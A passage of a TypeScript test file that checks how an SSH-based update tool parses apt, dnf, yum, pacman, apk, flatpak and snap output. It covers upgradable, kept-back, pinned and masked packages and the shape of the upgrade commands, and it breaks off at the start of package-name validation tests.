import { describe, test, expect } from "vitest";
import { aptParser } from "../../server/ssh/parsers/apt";
import { dnfParser } from "../../server/ssh/parsers/dnf";
import { yumParser } from "../../server/ssh/parsers/yum";
import { pacmanParser } from "../../server/ssh/parsers/pacman";
import { apkParser, APK_READ_WORLD_COMMAND, APK_SIMULATE_UPGRADE_COMMAND } from "../../server/ssh/parsers/apk";
import { flatpakParser } from "../../server/ssh/parsers/flatpak";
import { snapParser } from "../../server/ssh/parsers/snap";
import { validatePackageName } from "../../server/ssh/parsers/types";
import {
  getBuiltinInstalledPackageCommand,
  MAX_PACKAGE_SUMMARY_LENGTH,
  parseBuiltinInstalledPackages,
} from "../../server/ssh/installed-packages";

describe("installed package parsers", () => {
  test.each([
    ["Up 2 hours", "Running"],
    ["Up About a minute (healthy)", "Running (healthy)"],
    ["Up 5 seconds (health: starting)", "Running (health: starting)"],
    ["Up 3 days (Paused)", "Paused"],
    ["Exited (137) About an hour ago", "Exited (137)"],
    ["Exited (-1) 2 days ago (unhealthy)", "Exited (-1) (unhealthy)"],
    ["Restarting (1) Less than a second ago", "Restarting (1)"],
    ["Created", "Created"],
    ["", null],
  ])("keeps the container state %j without its duration", (status, summary) => {
    for (const engine of ["docker", "podman"]) {
      expect(parseBuiltinInstalledPackages(engine, `web\tnginx:stable\t\t\t${status}\n`)).toMatchObject([
        { packageName: "web", currentVersion: "nginx:stable", summary },
      ]);
    }
  });

  test.each([
    {
      manager: "apt",
      output: "curl\t8.0-1\tamd64\nmalformed\n",
      expected: { packageName: "curl", currentVersion: "8.0-1", architecture: "amd64" },
    },
    {
      manager: "dnf",
      output: "curl\t8.0-1.el9\tx86_64\n",
      expected: { packageName: "curl", currentVersion: "8.0-1.el9", architecture: "x86_64" },
    },
    {
      manager: "yum",
      output: "bash\t5.1-2.el7\tx86_64\n",
      expected: { packageName: "bash", currentVersion: "5.1-2.el7", architecture: "x86_64" },
    },
    {
      manager: "pacman",
      output: "Name            : linux\nVersion         : 6.7.5.arch1-1\nArchitecture    : x86_64\n\nmalformed\n",
      expected: { packageName: "linux", currentVersion: "6.7.5.arch1-1", architecture: "x86_64" },
    },
    {
      manager: "apk",
      output: "busybox-1.36.1-r7 x86_64 {busybox} (GPL-2.0-only) [installed]\nmalformed\n",
      expected: { packageName: "busybox", currentVersion: "1.36.1-r7", architecture: "x86_64" },
    },
    {
      manager: "flatpak",
      output: "org.example.App\t1.2.3\tx86_64\tflathub\n",
      expected: { packageName: "org.example.App", currentVersion: "1.2.3", architecture: "x86_64", repository: "flathub" },
    },
    {
      manager: "snap",
      output: "Name Version Rev Tracking Publisher Notes\nhello-world 6.4 29 latest/stable canonical** -\n",
      expected: { packageName: "hello-world", currentVersion: "6.4", architecture: null, repository: "snap" },
    },
  ])("parses $manager inventory output", ({ manager, output, expected }) => {
    expect(getBuiltinInstalledPackageCommand(manager)).toBeTruthy();
    expect(parseBuiltinInstalledPackages(manager, output)).toMatchObject([{
      pkgManager: manager,
      ...expected,
    }]);
  });

  test.each([
    {
      manager: "apt",
      output: "curl\t8.0-1\tamd64\tcommand line tool for transferring data with URL syntax\n",
      summary: "command line tool for transferring data with URL syntax",
    },
    { manager: "dnf", output: "curl\t8.0-1.el9\tx86_64\tA utility for getting files from remote servers\n", summary: "A utility for getting files from remote servers" },
    { manager: "yum", output: "bash\t5.1-2.el7\tx86_64\tThe GNU Bourne Again shell\n", summary: "The GNU Bourne Again shell" },
    {
      manager: "pacman",
      output: "Name            : linux\nVersion         : 6.7.5.arch1-1\nDescription     : The Linux kernel and modules\nArchitecture    : x86_64\n",
      summary: "The Linux kernel and modules",
    },
    { manager: "flatpak", output: "org.example.App\t1.2.3\tx86_64\tflathub\tAn example app\n", summary: "An example app" },
  ])("reads the $manager inventory summary", ({ manager, output, summary }) => {
    expect(parseBuiltinInstalledPackages(manager, output)).toEqual([
      expect.objectContaining({ packageName: expect.any(String), summary }),
    ]);
  });

  test("keeps inventory summaries on one safe, bounded line", () => {
    const [pkg] = parseBuiltinInstalledPackages(
      "apt",
      `tool\t1.0\tamd64\tfirst\tpart \u001b[31mred\u001b[0m\u0007 ${"x".repeat(400)}\n`,
    ) ?? [];
    expect(pkg.summary?.startsWith("first part red x")).toBe(true);
    expect(pkg.summary).not.toMatch(/[\u0000-\u001f]/);
    expect(pkg.summary?.length).toBeLessThanOrEqual(MAX_PACKAGE_SUMMARY_LENGTH);
    expect(pkg.summary?.endsWith("…")).toBe(true);
  });

  test("treats a missing or empty summary column as no summary", () => {
    expect(parseBuiltinInstalledPackages("apt", "curl\t8.0-1\tamd64\nwget\t1.21\tamd64\t\n")).toEqual([
      expect.objectContaining({ packageName: "curl", architecture: "amd64", summary: null }),
      expect.objectContaining({ packageName: "wget", architecture: "amd64", summary: null }),
    ]);
  });

  test("returns null for unsupported built-in managers", () => {
    expect(parseBuiltinInstalledPackages("custom", "pkg 1.0")).toBeNull();
  });
});

describe("AptParser", () => {
  test("parse normal output", () => {
    const stdout =
      "curl/jammy-updates 7.81.0-1ubuntu1.18 amd64 [upgradable from: 7.81.0-1ubuntu1.16]\n" +
      "libcurl4/jammy-updates 7.81.0-1ubuntu1.18 amd64 [upgradable from: 7.81.0-1ubuntu1.16]\n";
    const updates = aptParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(2);
    expect(updates[0].packageName).toBe("curl");
    expect(updates[0].currentVersion).toBe("7.81.0-1ubuntu1.16");
    expect(updates[0].newVersion).toBe("7.81.0-1ubuntu1.18");
    expect(updates[0].architecture).toBe("amd64");
    expect(updates[0].repository).toBe("jammy-updates");
    expect(updates[0].pkgManager).toBe("apt");
  });

  test("parse security update", () => {
    const stdout =
      "openssl/jammy-security 3.0.2-0ubuntu1.18 amd64 [upgradable from: 3.0.2-0ubuntu1.16]\n";
    const updates = aptParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(1);
    expect(updates[0].isSecurity).toBe(true);
  });

  test("marks kept-back packages from simulation output", () => {
    const listStdout = [
      "curl/jammy-updates 7.81.0-1ubuntu1.18 amd64 [upgradable from: 7.81.0-1ubuntu1.16]",
      "libcamera-ipa/jammy-updates 1.0 amd64 [upgradable from: 0.9]",
    ].join("\n");
    const updates = aptParser.parseCheckOutput("", "", 0, {
      commandResults: [
        {
          command: "DEBIAN_FRONTEND=noninteractive apt list --upgradable 2>/dev/null | tail -n +2",
          stdout: listStdout,
          stderr: "",
          exitCode: 0,
        },
        {
          command: "DEBIAN_FRONTEND=noninteractive apt-get -s -o Debug::NoLocking=1 upgrade 2>&1",
          stdout: "Inst curl [7.81.0-1ubuntu1.16] (7.81.0-1ubuntu1.18 Ubuntu:22.04/jammy-updates [amd64])",
          stderr: "",
          exitCode: 0,
        },
      ],
    });

    expect(updates).toHaveLength(2);
    expect(updates.find((update) => update.packageName === "curl")?.isKeptBack).toBe(false);
    expect(updates.find((update) => update.packageName === "libcamera-ipa")?.isKeptBack).toBe(true);
  });

  test("parse empty output", () => {
    const updates = aptParser.parseCheckOutput("", "", 0);
    expect(updates).toHaveLength(0);
  });

  test("parse malformed lines", () => {
    const stdout =
      "this is not a valid line\ncurl/repo 1.0 amd64 [upgradable from: 0.9]\n";
    const updates = aptParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(1);
    expect(updates[0].packageName).toBe("curl");
  });

  test("get commands", () => {
    const cmds = aptParser.getCheckCommands();
    expect(cmds).toHaveLength(4);
    expect(cmds[0]).toContain("dpkg --audit");
    expect(cmds[0]).not.toContain("sudo -S -p '' -v");
    expect(cmds[0]).toContain("sudo -S -p '' dpkg --audit");
    expect(cmds[1]).toContain("sudo -S -p '' apt-get -o DPkg::Lock::Timeout=60 update -qq");
    expect(cmds[0]).not.toContain("sudo -S -p '' sh \"$apt_check_script\"");
    expect(cmds[0]).not.toContain("LUDASH_APT_CHECK");
    expect(cmds[3]).toContain("Debug::NoLocking=1");
  });

  test("upgrade commands", () => {
    expect(aptParser.getUpgradeAllCommand()).toContain("apt-get");
    expect(aptParser.getUpgradeAllCommand()).toContain("upgrade");
    expect(aptParser.getUpgradePackageCommand("curl")).toContain("curl");
  });

  test("upgrade command uses configured full-upgrade mode", () => {
    expect(
      aptParser.getUpgradeAllCommand({ defaultUpgradeMode: "full-upgrade" }),
    ).toContain("full-upgrade");
  });

  test("full upgrade command", () => {
    const cmd = aptParser.getFullUpgradeAllCommand();
    expect(cmd).not.toBeNull();
    expect(cmd).toContain("full-upgrade");
    expect(cmd).toContain("apt-get");
  });
});

describe("DnfParser", () => {
  test("parse normal output", () => {
    const stdout =
      "curl.x86_64                        7.76.1-26.el9_3.3        baseos\n" +
      "vim-common.x86_64                  9.0.2081-1.el9           appstream\n" +
      "EXIT:100\n";
    const updates = dnfParser.parseCheckOutput(stdout, "", 100);
    expect(updates).toHaveLength(2);
    expect(updates[0].packageName).toBe("curl");
    expect(updates[0].architecture).toBe("x86_64");
    expect(updates[0].newVersion).toBe("7.76.1-26.el9_3.3");
    expect(updates[0].repository).toBe("baseos");
  });

  test("exit code 100 is success", () => {
    const stdout = "pkg.x86_64 1.0 repo\nEXIT:100\n";
    const updates = dnfParser.parseCheckOutput(stdout, "", 100);
    expect(updates).toHaveLength(1);
  });

  test("exit code 0 no updates", () => {
    const stdout = "EXIT:0\n";
    const updates = dnfParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(0);
  });

  test("skip metadata lines", () => {
    const stdout =
      "Last metadata expiration check: 0:45:32 ago\n" +
      "curl.x86_64 1.0 repo\n" +
      "EXIT:100\n";
    const updates = dnfParser.parseCheckOutput(stdout, "", 100);
    expect(updates).toHaveLength(1);
  });

  test("empty output", () => {
    const updates = dnfParser.parseCheckOutput("", "", 0);
    expect(updates).toHaveLength(0);
  });

  test("full upgrade command", () => {
    const cmd = dnfParser.getFullUpgradeAllCommand();
    expect(cmd).not.toBeNull();
    expect(cmd).toContain("distro-sync");
  });

  test("uses configured upgrade defaults and refresh mode", () => {
    expect(
      dnfParser.getUpgradeAllCommand({ defaultUpgradeMode: "distro-sync" }),
    ).toContain("distro-sync");
    expect(
      dnfParser.getCheckCommands({ refreshMetadataOnCheck: true })[0],
    ).toContain("check-update --refresh --quiet");
  });

  test("keeps signing-key acceptance disabled by default", () => {
    expect(dnfParser.getCheckCommands()[0]).not.toContain(" -y check-update");
  });

  test("can opt into automatic signing-key acceptance during checks", () => {
    const command = dnfParser.getCheckCommands({ autoAcceptNewSigningKeysOnCheck: true })[0];
    expect(command).toContain("sudo -S -p '' dnf -y check-update --quiet");
    expect(command).toContain("dnf -y check-update --quiet");
  });

  test("keeps automatic EULA acceptance disabled by default for upgrades", () => {
    const fullUpgrade = dnfParser.getFullUpgradeAllCommand();
    expect(dnfParser.getUpgradeAllCommand()).not.toContain("ACCEPT_EULA=Y");
    expect(fullUpgrade).not.toBeNull();
    expect(fullUpgrade).not.toContain("ACCEPT_EULA=Y");
    expect(dnfParser.getUpgradePackageCommand("curl")).not.toContain("ACCEPT_EULA=Y");
  });

  test("can opt into automatic EULA acceptance during upgrades", () => {
    const fullUpgrade = dnfParser.getFullUpgradeAllCommand({
      defaultUpgradeMode: "distro-sync",
      autoAcceptEulaOnUpgrade: true,
    });
    expect(
      dnfParser.getUpgradeAllCommand({ autoAcceptEulaOnUpgrade: true }),
    ).toContain("ACCEPT_EULA=Y dnf upgrade -y");
    expect(fullUpgrade).not.toBeNull();
    expect(fullUpgrade).toContain("ACCEPT_EULA=Y dnf distro-sync -y");
    expect(
      dnfParser.getUpgradePackagesCommand(["curl", "vim"], { autoAcceptEulaOnUpgrade: true }),
    ).toContain("ACCEPT_EULA=Y dnf upgrade -y curl vim");
  });

  test("ignores GPG import chatter before package output", () => {
    const stdout = [
      "Importing GPG key 0x51312F3F:",
      'Userid     : "GitLab B.V. (package repository signing key) <packages@gitlab.com>"',
      "Fingerprint: F640 3F65 44A3 8863 DAA0 B6E0 3F01 618A 5131 2F3F",
      "From       : https://packages.gitlab.com/gitlab/gitlab-ce/gpgkey",
      "Is this ok [y/N]: y",
      "",
      "gitlab-ce.x86_64 18.9.2-ce.0.el9 gitlab_gitlab-ce",
      "EXIT:100",
    ].join("\n");

    const updates = dnfParser.parseCheckOutput(stdout, "", 0);

    expect(updates).toHaveLength(1);
    expect(updates[0]).toMatchObject({
      packageName: "gitlab-ce",
      architecture: "x86_64",
      newVersion: "18.9.2-ce.0.el9",
      repository: "gitlab_gitlab-ce",
    });
  });
});

describe("YumParser", () => {
  test("inherits dnf parsing", () => {
    const stdout = "curl.x86_64 1.0 updates\nEXIT:100\n";
    const updates = yumParser.parseCheckOutput(stdout, "", 100);
    expect(updates).toHaveLength(1);
    expect(updates[0].pkgManager).toBe("yum");
  });

  test("yum commands", () => {
    expect(yumParser.getUpgradeAllCommand()).toContain("yum");
    expect(yumParser.getCheckCommands()[0]).toContain("yum");
  });

  test("can opt into automatic signing-key acceptance during checks", () => {
    const command = yumParser.getCheckCommands({ autoAcceptNewSigningKeysOnCheck: true })[0];
    expect(command).toContain("sudo -S -p '' yum -y check-update --quiet");
    expect(command).toContain("yum -y check-update --quiet");
  });

  test("keeps automatic EULA acceptance disabled by default for upgrades", () => {
    expect(yumParser.getUpgradeAllCommand()).not.toContain("ACCEPT_EULA=Y");
    expect(yumParser.getUpgradePackageCommand("curl")).not.toContain("ACCEPT_EULA=Y");
  });

  test("can opt into automatic EULA acceptance during upgrades", () => {
    expect(
      yumParser.getUpgradeAllCommand({ autoAcceptEulaOnUpgrade: true }),
    ).toContain("ACCEPT_EULA=Y yum update -y");
    expect(
      yumParser.getUpgradePackagesCommand(["curl", "vim"], { autoAcceptEulaOnUpgrade: true }),
    ).toContain("ACCEPT_EULA=Y yum update -y curl vim");
  });

  test("no full upgrade command", () => {
    expect(yumParser.getFullUpgradeAllCommand()).toBeNull();
  });
});

describe("PacmanParser", () => {
  test("marks IgnorePkg entries as kept back", () => {
    const updates = pacmanParser.parseCheckOutput(
      "brotli 1.2.0-1 -> 1.2.1-1 [ignored]\ncurl 8.14.0-2 -> 8.23.0-1\n",
      "",
      0,
    );
    expect(updates).toEqual([
      expect.objectContaining({ packageName: "brotli", newVersion: "1.2.1-1", isKeptBack: true }),
      expect.objectContaining({ packageName: "curl", newVersion: "8.23.0-1", isKeptBack: false }),
    ]);
  });

  test("parse normal output", () => {
    const stdout =
      "linux 6.7.4.arch1-1 -> 6.7.5.arch1-1\n" +
      "firefox 122.0-1 -> 122.0.1-1\n";
    const updates = pacmanParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(2);
    expect(updates[0].packageName).toBe("linux");
    expect(updates[0].currentVersion).toBe("6.7.4.arch1-1");
    expect(updates[0].newVersion).toBe("6.7.5.arch1-1");
  });

  test("empty output", () => {
    const updates = pacmanParser.parseCheckOutput("", "", 0);
    expect(updates).toHaveLength(0);
  });

  test("commands", () => {
    const cmds = pacmanParser.getCheckCommands();
    expect(cmds).toHaveLength(2);
    expect(cmds[0]).toContain("pacman -Sy");
    expect(cmds[1]).toContain("pacman -Qu");
    expect(cmds[1]).toContain('if [ "$rc" -eq 1 ]');
  });

  test("can skip database refresh on checks", () => {
    const cmds = pacmanParser.getCheckCommands({ refreshDatabasesOnCheck: false });
    expect(cmds).toHaveLength(1);
    expect(cmds[0]).toContain("pacman -Qu");
  });

  test("no full upgrade command", () => {
    expect(pacmanParser.getFullUpgradeAllCommand()).toBeNull();
  });
});

describe("ApkParser", () => {
  test("parse normal output", () => {
    const stdout =
      "musl-1.2.3-r4 x86_64 {musl} (MIT) [upgradable from: musl-1.2.3-r3]\n" +
      "busybox-1.35.0-r18 x86_64 {busybox} (GPL-2.0-only) [upgradable from: busybox-1.35.0-r17]\n";
    const updates = apkParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(2);
    expect(updates[0].packageName).toBe("musl");
    expect(updates[0].currentVersion).toBe("1.2.3-r3");
    expect(updates[0].newVersion).toBe("1.2.3-r4");
    expect(updates[0].architecture).toBe("x86_64");
    expect(updates[0].repository).toBe("musl");
    expect(updates[0].pkgManager).toBe("apk");
  });

  test("handles hyphenated package names", () => {
    const stdout =
      "ca-certificates-bundle-20240226-r0 x86_64 {ca-certificates} (MPL-2.0 AND MIT) [upgradable from: ca-certificates-bundle-20211220-r0]\n";
    const updates = apkParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(1);
    expect(updates[0].packageName).toBe("ca-certificates-bundle");
    expect(updates[0].currentVersion).toBe("20211220-r0");
    expect(updates[0].newVersion).toBe("20240226-r0");
  });

  test("parse empty output", () => {
    const updates = apkParser.parseCheckOutput("", "", 0);
    expect(updates).toHaveLength(0);
  });

  test("ignores malformed lines", () => {
    const stdout =
      "this is not valid\n" +
      "musl-1.2.3-r4 x86_64 {musl} (MIT) [upgradable from: musl-1.2.3-r3]\n";
    const updates = apkParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(1);
    expect(updates[0].packageName).toBe("musl");
  });

  test("commands", () => {
    const cmds = apkParser.getCheckCommands();
    expect(cmds).toHaveLength(4);
    expect(cmds[0]).toContain("apk update");
    expect(cmds[1]).toContain("apk list -u");
    expect(cmds[2]).toBe(APK_READ_WORLD_COMMAND);
    expect(cmds[3]).toBe(APK_SIMULATE_UPGRADE_COMMAND);
    expect(apkParser.getUpgradeAllCommand()).toContain("apk upgrade");
    expect(apkParser.getUpgradePackageCommand("busybox")).toContain("apk upgrade busybox");
  });

  test("can skip index refresh on checks", () => {
    const cmds = apkParser.getCheckCommands({ refreshIndexesOnCheck: false });
    expect(cmds).toHaveLength(3);
    expect(cmds[0]).toContain("apk list -u");
  });

  describe("pinned packages", () => {
    const list = [
      "libcrypto3-3.3.7-r0 x86_64 {openssl} (Apache-2.0) [upgradable from: libcrypto3-3.3.6-r0]",
      "libssl3-3.3.7-r0 x86_64 {openssl} (Apache-2.0) [upgradable from: libssl3-3.3.6-r0]",
      "zlib-1.3.2-r0 x86_64 {zlib} (Zlib) [upgradable from: zlib-1.3.1-r1]",
    ].join("\n");

    function parse(simulation: string | null) {
      const commandResults = [
        { command: "# List\napk list -u 2>/dev/null", stdout: list, stderr: "", exitCode: 0 },
        ...(simulation === null
          ? []
          : [{ command: "apk upgrade --simulate 2>&1 || true", stdout: simulation, stderr: "", exitCode: 0 }]),
      ];
      const last = commandResults[commandResults.length - 1];
      const updates = apkParser.parseCheckOutput(last.stdout, "", 0, { commandResults });
      return Object.fromEntries(updates.map((update) => [update.packageName, update.isKeptBack]));
    }

    test("marks packages missing from an apk 2 simulation as kept back", () => {
      expect(parse("(1/1) Upgrading zlib (1.3.1-r1 -> 1.3.2-r0)\nOK: 8 MiB in 14 packages\n")).toEqual({
        libcrypto3: true,
        libssl3: true,
        zlib: false,
      });
    });

    test("understands the padded apk 3 counter and its preupgrade warning", () => {
      expect(parse(
        "WARNING: This simulation might not reliable as a preupgrade is available.\n" +
        "( 1/65) Upgrading zlib (1.3.1-r1 -> 1.3.2-r0)\n" +
        "( 2/65) Upgrading libssl3 (3.3.6-r0 -> 3.3.7-r0)\n" +
        "OK: 11.3 MiB in 136 packages\n",
      )).toEqual({ libcrypto3: true, libssl3: false, zlib: false });
    });

    function parseVersions(listLines: string[], simulation: string) {
      const commandResults = [
        { command: "apk list -u 2>/dev/null", stdout: listLines.join("\n"), stderr: "", exitCode: 0 },
        { command: "apk upgrade --simulate 2>&1 || true", stdout: simulation, stderr: "", exitCode: 0 },
      ];
      return apkParser
        .parseCheckOutput(simulation, "", 0, { commandResults })
        .map((update) => [update.packageName, update.newVersion, update.isKeptBack]);
    }
    const musl = (version: string) =>
      `musl-${version} x86_64 {musl} (MIT) [upgradable from: musl-1.2.5-r1]`;

    test("returns only the version the simulation installs when several are listed", () => {
      expect(parseVersions(
        [musl("1.2.5-r4"), musl("1.2.5-r13")],
        "(2/15) Upgrading musl (1.2.5-r1 -> 1.2.5-r4)\nOK: 8 MiB in 14 packages\n",
      )).toEqual([["musl", "1.2.5-r4", false]]);
    });

    test("returns the newest listed version as kept back when the simulation installs none", () => {
      expect(parseVersions(
        [musl("1.2.5-r4"), musl("1.2.5-r13")],
        "OK: 8 MiB in 14 packages\n",
      )).toEqual([["musl", "1.2.5-r13", true]]);
    });

    test("reports the permitted version when the listing does not offer it", () => {
      expect(parseVersions(
        [musl("1.2.5-r13")],
        "(1/1) Upgrading musl (1.2.5-r1 -> 1.2.5-r4)\nOK: 8 MiB in 14 packages\n",
      )).toEqual([["musl", "1.2.5-r4", false]]);
    });

    test("recognizes packages upgraded through a tagged world entry", () => {
      expect(parseVersions(
        [musl("1.2.5-r4")],
        "(5/6) Upgrading musl@v322 (1.2.5-r1 -> 1.2.5-r13)\nOK: 8 MiB in 14 packages\n",
      )).toEqual([["musl", "1.2.5-r13", false]]);
    });

    test("marks everything as kept back when the simulation succeeds with nothing to do", () => {
      expect(parse("OK: 8 MiB in 14 packages\n")).toEqual({ libcrypto3: true, libssl3: true, zlib: true });
    });

    test("marks nothing when the simulation fails", () => {
      expect(parse(
        "ERROR: unable to select packages:\n" +
        "  does-not-exist-pkg (no such package):\n" +
        "    required by: world[does-not-exist-pkg]\n",
      )).toEqual({ libcrypto3: false, libssl3: false, zlib: false });
    });

    test("marks nothing when a script override has no simulation step", () => {
      expect(parse(null)).toEqual({ libcrypto3: false, libssl3: false, zlib: false });
    });
  });

  test("no full upgrade command", () => {
    expect(apkParser.getFullUpgradeAllCommand()).toBeNull();
  });
});

describe("FlatpakParser masks", () => {
  function parse(masks: string, updates: string[]) {
    const stdout = [
      "===INSTALLED===",
      "org.gnome.Calculator\t50.0",
      "===MASKED===",
      masks,
      "===UPDATES===",
      ...updates,
    ].join("\n");
    return Object.fromEntries(
      flatpakParser.parseCheckOutput(stdout, "", 0).map((update) => [
        `${update.packageName}//${update.newVersion}`,
        update.isKeptBack,
      ]),
    );
  }
  const row = (app: string, branch = "stable", arch = "x86_64", kind = "app") =>
    `Name\t${app}\t1.0\t${branch}\tflathub\t${kind}/${app}/${arch}/${branch}`;
  const isMasked = (mask: string, ...ref: [string, string?, string?, string?]) =>
    parse(`  ${mask}`, [row(...ref)])[`${ref[0]}//1.0`];

  test("marks exact and wildcard masks as kept back", () => {
    expect(parse("  org.gnome.Calculator\n  org.gnome.Log*", [
      row("org.gnome.Calculator"),
      row("org.gnome.Logs"),
      row("org.gnome.Weather"),
    ])).toEqual({
      "org.gnome.Calculator//1.0": true,
      "org.gnome.Logs//1.0": true,
      "org.gnome.Weather//1.0": false,
    });
  });

  test("honors the branch in a mask", () => {
    expect(isMasked("org.gnome.Evince//stable", "org.gnome.Evince")).toBe(true);
    expect(isMasked("org.gnome.Evince//stable", "org.gnome.Evince", "beta")).toBe(false);
  });

  test("honors the architecture in a mask", () => {
    expect(isMasked("org.gnome.Evince/x86_64", "org.gnome.Evince")).toBe(true);
    expect(isMasked("org.gnome.Evince/i386", "org.gnome.Evince")).toBe(false);
    expect(isMasked("org.gnome.*/i386", "org.gnome.Evince")).toBe(false);
  });

  test("honors the ref type in a mask", () => {
    expect(isMasked("app/org.gnome.Evince", "org.gnome.Evince")).toBe(true);
    expect(isMasked("runtime/org.gnome.Evince", "org.gnome.Evince")).toBe(false);
    expect(isMasked("org.gnome.Platform", "org.gnome.Platform", "50", "x86_64", "runtime")).toBe(true);
    expect(isMasked("app/org.gnome.Platform", "org.gnome.Platform", "50", "x86_64", "runtime")).toBe(false);
    expect(isMasked("app/org.gnome.Evince/x86_64/stable", "org.gnome.Evince")).toBe(true);
  });

  test("a masked branch does not replace an unmasked branch of the same ID", () => {
    const app = "org.gnome.Platform";
    for (const branches of [["50", "51"], ["51", "50"]]) {
      const stdout = [
        "===MASKED===",
        `  ${app}//50`,
        "===UPDATES===",
        ...branches.map((branch) => row(app, branch, "x86_64", "runtime")),
      ].join("\n");
      const updates = flatpakParser.parseCheckOutput(stdout, "", 0);
      expect(updates).toHaveLength(1);
      expect(updates[0].isKeptBack).toBe(false);
    }
  });

  test("marks nothing when the output has no ref column", () => {
    const stdout = "===MASKED===\n  org.gnome.Evince\n===UPDATES===\nName\torg.gnome.Evince\t1.0\tstable\tflathub";
    expect(flatpakParser.parseCheckOutput(stdout, "", 0)[0].isKeptBack).toBe(false);
  });

  test("does not treat dots in a mask as wildcards", () => {
    expect(parse("  org.gnome.Log", [row("orgXgnomeXLog"), row("org.gnome.Logs")])).toEqual({
      "orgXgnomeXLog//1.0": false,
      "org.gnome.Logs//1.0": false,
    });
  });

  test("keeps reading installed versions and ignores non-pattern mask output", () => {
    const stdout = "===INSTALLED===\norg.gnome.Calculator\t50.0\n===MASKED===\nNo masked patterns\n===UPDATES===\n" + row("org.gnome.Calculator");
    expect(flatpakParser.parseCheckOutput(stdout, "", 0)).toEqual([
      expect.objectContaining({ packageName: "org.gnome.Calculator", currentVersion: "50.0", isKeptBack: false }),
    ]);
  });

  test("the check command lists masks between the installed and updates sections", () => {
    const [command] = flatpakParser.getCheckCommands({ refreshAppstreamOnCheck: false });
    expect(command.indexOf("===INSTALLED===")).toBeLessThan(command.indexOf("flatpak mask"));
    expect(command.indexOf("flatpak mask")).toBeLessThan(command.indexOf("===UPDATES==="));
    expect(command).not.toContain("--user");
  });
});

describe("FlatpakParser", () => {
  test("parse combined output with installed versions", () => {
    const stdout =
      "===INSTALLED===\n" +
      "org.mozilla.firefox\t121.0\n" +
      "org.gnome.Calculator\t45.0\n" +
      "===UPDATES===\n" +
      "Firefox\torg.mozilla.firefox\t122.0\tstable\tflathub\n" +
      "Calculator\torg.gnome.Calculator\t\tstable\tflathub\n";
    const updates = flatpakParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(2);
    expect(updates[0].packageName).toBe("org.mozilla.firefox");
    expect(updates[0].currentVersion).toBe("121.0");
    expect(updates[0].newVersion).toBe("122.0");
    expect(updates[1].packageName).toBe("org.gnome.Calculator");
    expect(updates[1].currentVersion).toBe("45.0");
    expect(updates[1].newVersion).toBeNull();
  });

  test("parse without markers (legacy fallback)", () => {
    const stdout = "Firefox\torg.mozilla.firefox\t122.0\tstable\tflathub\n";
    const updates = flatpakParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(1);
    expect(updates[0].packageName).toBe("org.mozilla.firefox");
    expect(updates[0].newVersion).toBe("122.0");
    expect(updates[0].currentVersion).toBeNull();
  });

  test("empty", () => {
    const updates = flatpakParser.parseCheckOutput("", "", 0);
    expect(updates).toHaveLength(0);
  });

  test("can skip appstream refresh on checks", () => {
    const cmds = flatpakParser.getCheckCommands({ refreshAppstreamOnCheck: false });
    expect(cmds).toHaveLength(1);
    expect(cmds[0]).toContain("flatpak remote-ls --updates");
  });

  test("no full upgrade command", () => {
    expect(flatpakParser.getFullUpgradeAllCommand()).toBeNull();
  });
});

describe("SnapParser holds", () => {
  test("marks snaps held in snap list as kept back", () => {
    const stdout = [
      "===INSTALLED===",
      "Name    Version   Rev   Tracking       Publisher    Notes",
      "core22  20260824  2955  latest/stable  canonical**  base,held",
      "jq      1.5       6     latest/stable  mvo          held",
      "yq      4.0       10    latest/stable  mikefarah    -",
      "===UPDATES===",
      "Name    Version   Rev   Size    Publisher    Notes",
      "core22  20260909  2987  77.6MB  canonical**  base",
      "jq      1.6       7     1MB     mvo          -",
      "yq      4.1       11    1MB     mikefarah    -",
    ].join("\n");
    expect(snapParser.parseCheckOutput(stdout, "", 0).map((update) => [update.packageName, update.isKeptBack])).toEqual([
      ["core22", true],
      ["jq", true],
      ["yq", false],
    ]);
  });
});

describe("SnapParser", () => {
  test("parse combined output with installed versions", () => {
    const stdout =
      "===INSTALLED===\n" +
      "Name      Version   Rev    Tracking       Publisher   Notes\n" +
      "firefox   121.0     3500   latest/stable  mozilla     -\n" +
      "vlc       3.0.18    400    latest/stable  videolan    -\n" +
      "===UPDATES===\n" +
      "Name      Version   Rev   Publisher   Notes\n" +
      "firefox   122.0     123   mozilla     -\n" +
      "vlc       3.0.20    456   videolan    -\n";
    const updates = snapParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(2);
    expect(updates[0].packageName).toBe("firefox");
    expect(updates[0].currentVersion).toBe("121.0");
    expect(updates[0].newVersion).toBe("122.0");
    expect(updates[1].packageName).toBe("vlc");
    expect(updates[1].currentVersion).toBe("3.0.18");
    expect(updates[1].newVersion).toBe("3.0.20");
  });

  test("parse without markers (legacy fallback)", () => {
    const stdout =
      "Name      Version   Rev   Publisher   Notes\n" +
      "firefox   122.0     123   mozilla     -\n";
    const updates = snapParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(1);
    expect(updates[0].packageName).toBe("firefox");
    expect(updates[0].newVersion).toBe("122.0");
    expect(updates[0].currentVersion).toBeNull();
  });

  test("no updates message", () => {
    const stdout =
      "===INSTALLED===\n" +
      "Name      Version   Rev    Tracking       Publisher   Notes\n" +
      "firefox   121.0     3500   latest/stable  mozilla     -\n" +
      "===UPDATES===\n" +
      "All snaps up to date.\n";
    const updates = snapParser.parseCheckOutput(stdout, "", 0);
    expect(updates).toHaveLength(0);
  });

  test("empty", () => {
    const updates = snapParser.parseCheckOutput("", "", 0);
    expect(updates).toHaveLength(0);
  });

  test("no full upgrade command", () => {
    expect(snapParser.getFullUpgradeAllCommand()).toBeNull();
  });
});

describe("Package Name Validation", () => {
  test("valid package names pass", () => {
    expect(validatePackageName("curl")).toBe("curl");
    expect(validatePackageName("libcurl4")).toBe("libcurl4");
    expect(validatePackageName("vim-common.x86_64")).toBe("vim-common.x86_64");
    expect(validatePackageName("python3.11")).toBe("python3.11");
    expect(validatePackageName("gcc-c++")).toBe("gcc-c++");
